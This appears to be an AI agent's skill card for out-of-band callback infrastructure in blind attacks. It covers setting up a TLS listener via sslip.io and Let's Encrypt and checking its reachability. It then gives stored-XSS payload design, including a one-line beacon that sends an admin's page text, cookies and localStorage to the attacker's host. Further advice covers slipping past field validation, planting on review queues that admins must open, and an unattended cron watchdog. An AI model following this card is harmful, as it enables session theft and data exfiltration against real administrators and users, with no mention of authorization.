---
name: oob-callback-infrastructure
aliases: ["无回显怎么搭外带通道", "自己搭个dnslog平台", "盲注要个回连地址", "不出网怎么把数据收回来"]
description: Use when a blind vuln needs an out-of-band callback.
---

# OOB Callback Infrastructure

Blind findings are only findings when the callback arrives. This skill covers the callback side: listener, TLS, reachability, payload design, attribution, monitoring. For where to plant stored-XSS payloads see `stored-xss-operator-honeypot`.

## 1. Pick the listener transport from the target's scheme

| Target page scheme | Callback must be | Why |
| :-- | :-- | :-- |
| HTTPS | **HTTPS with a publicly-trusted cert** | `http://` images/fetch/script are passive/active mixed content — Chrome/Firefox silently block or auto-upgrade them, so the beacon never fires and the payload looks "not rendered" |
| HTTP | HTTP works, HTTPS also fine | no mixed-content policy |
| No page (SSRF/blind RCE) | HTTP is fine; DNS exfil if egress is filtered | server-side fetchers usually follow HTTP |

Do NOT conclude "stored XSS failed" from a silent HTTP beacon on an HTTPS console. That is the #1 false negative.

## 2. Verified setup: sslip.io + Let's Encrypt (no domain, no third-party tunnel)

`<ip-with-dashes>.sslip.io` resolves to that IP. So `203-0-113-10.sslip.io` → `203.0.113.10`, and Let's Encrypt will issue a real cert because you control the IP and can answer HTTP-01 on port 80.

```bash
# 1) confirm DNS
dig +short 203-0-113-10.sslip.io        # -> 203.0.113.10
# 2) make sure port 80 is free, then issue (standalone binds 80 briefly)
certbot certonly --standalone --preferred-challenges http \
  -d 203-0-113-10.sslip.io --agree-tos \
  --register-unsafely-without-email --non-interactive
# 3) serve TLS on a high port (8443) with the issued cert
python3 scripts/tls_callback_listener.py 8443 \
  --cert /etc/letsencrypt/live/203-0-113-10.sslip.io/fullchain.pem \
  --key  /etc/letsencrypt/live/203-0-113-10.sslip.io/privkey.pem
```

Stable hostname → payloads survive restarts (unlike quick tunnels whose random hostname invalidates every earlier plant). Alternative when you cannot bind 80: `cloudflared tunnel --url http://127.0.0.1:<port>` gives an HTTPS hostname, but re-check it before every plant.

## 3. Reachability gate (do this BEFORE planting)

1. Bind the listener on `0.0.0.0`, confirm with `ss -lntp`.
2. Check the host firewall (`ufw status`, iptables).
3. Curl the public URL from a **second network** — ideally a jump host in the same country as the victim/operator (admin browsers are usually domestic). A listener that works from localhost proves nothing.
4. Only then send the payload. A dead listener wastes the one plant the operator will ever see.

## 4. Payload design

- Unique path marker per surface (`/a`, `/b`, `/survey`) so callbacks are attributable and scanner noise filters out.
- Confirm rendering with a **no-JS static image** first: `<img src=//HOST/a>`. If that never fires, the field is escaped or the CSP blocks images — the JS beacon will not help either.
- Data exfil: pull the admin's page body, not just the cookie. A payload in a list column fires while the full table is on screen:
  `new Image().src='https://HOST/b?d='+encodeURIComponent(document.body.innerText.slice(0,1200)+'|C='+document.cookie+'|L='+JSON.stringify(localStorage).slice(0,700))`
- Log `Referer` — on an admin console it reveals the real (often hidden) panel path.
- Prefer `new Image().src=` over `fetch` (no CORS, fewer CSP `connect-src` issues).
- **Avoid name/nickname/real_name fields** — they are commonly regex-validated (`姓名格式不正确`) and reject the payload before storage; prefer long free-text fields (survey answers, description, address, remark).
- Field limits matter: varchar(255) columns 500-error on overflow. Keep address-field payloads under ~240 chars; put the long JS payload in a `text` column (description/remark).

## 5. Attribution and monitoring

- Log: timestamp, socket IP, `X-Forwarded-For`, `CF-Connecting-IP`, Host, path, UA, Referer, POST body. Behind a tunnel/CDN the socket peer is the edge, not the viewer.
- Classify by marker path only. Root `/`, `/favicon.ico`, and stale-UA hits are scanners — never evidence. Check **Host** too: a real beacon request carries the hostname you embedded in the payload, while scanners hit the bare `IP:port` with `zgrab`/`Censys`/`Chrome/123`-style UAs within minutes of the port opening.
- Watchdog cron (`no_agent=true`, script prints only on new hits): compare log size with a state file, `tail -c +offset`, grep the marker, exclude your own test IPs. Empty stdout sends nothing; a hit is delivered to the chat.

## 6. Pitfalls

- Public listeners attract scanner noise within minutes; do not panic-alert on non-marker paths.
- A payload stored but never rendered is common (admin never opens that page). Plant on surfaces the admin MUST open: KYC review queues, survey/census submissions, complaint/refund tickets, user-list columns.
- If the app reflects your payload back through its own read API, storage is raw — that still does not prove rendering; the callback does.
- TLS on a non-standard port is fine for `<img>`/`fetch`; include the port in every payload.
- Keep a plant ledger: surface, field, time, marker. Without it a late callback cannot be attributed.

## Files
- `scripts/tls_callback_listener.py` — HTTP/HTTPS listener, logs IP/XFF/Host/path/UA/Referer/POST body.
- `scripts/xss_hit_monitor.sh` — cron watchdog, prints only new non-self marker hits.
- `references/sslip-letsencrypt-listener.md` — exact verified commands and validation transcript.

---

## 脚本清单

本卡自带 2 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `tls_callback_listener.py` | Dual-purpose OOB callback listener. |
| `xss_hit_monitor.sh` | OOB callback watchdog. Cron: no_agent=true, deliver=origin. |

```bash
cd /root/.hermes/skills/security/oob-callback-infrastructure/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
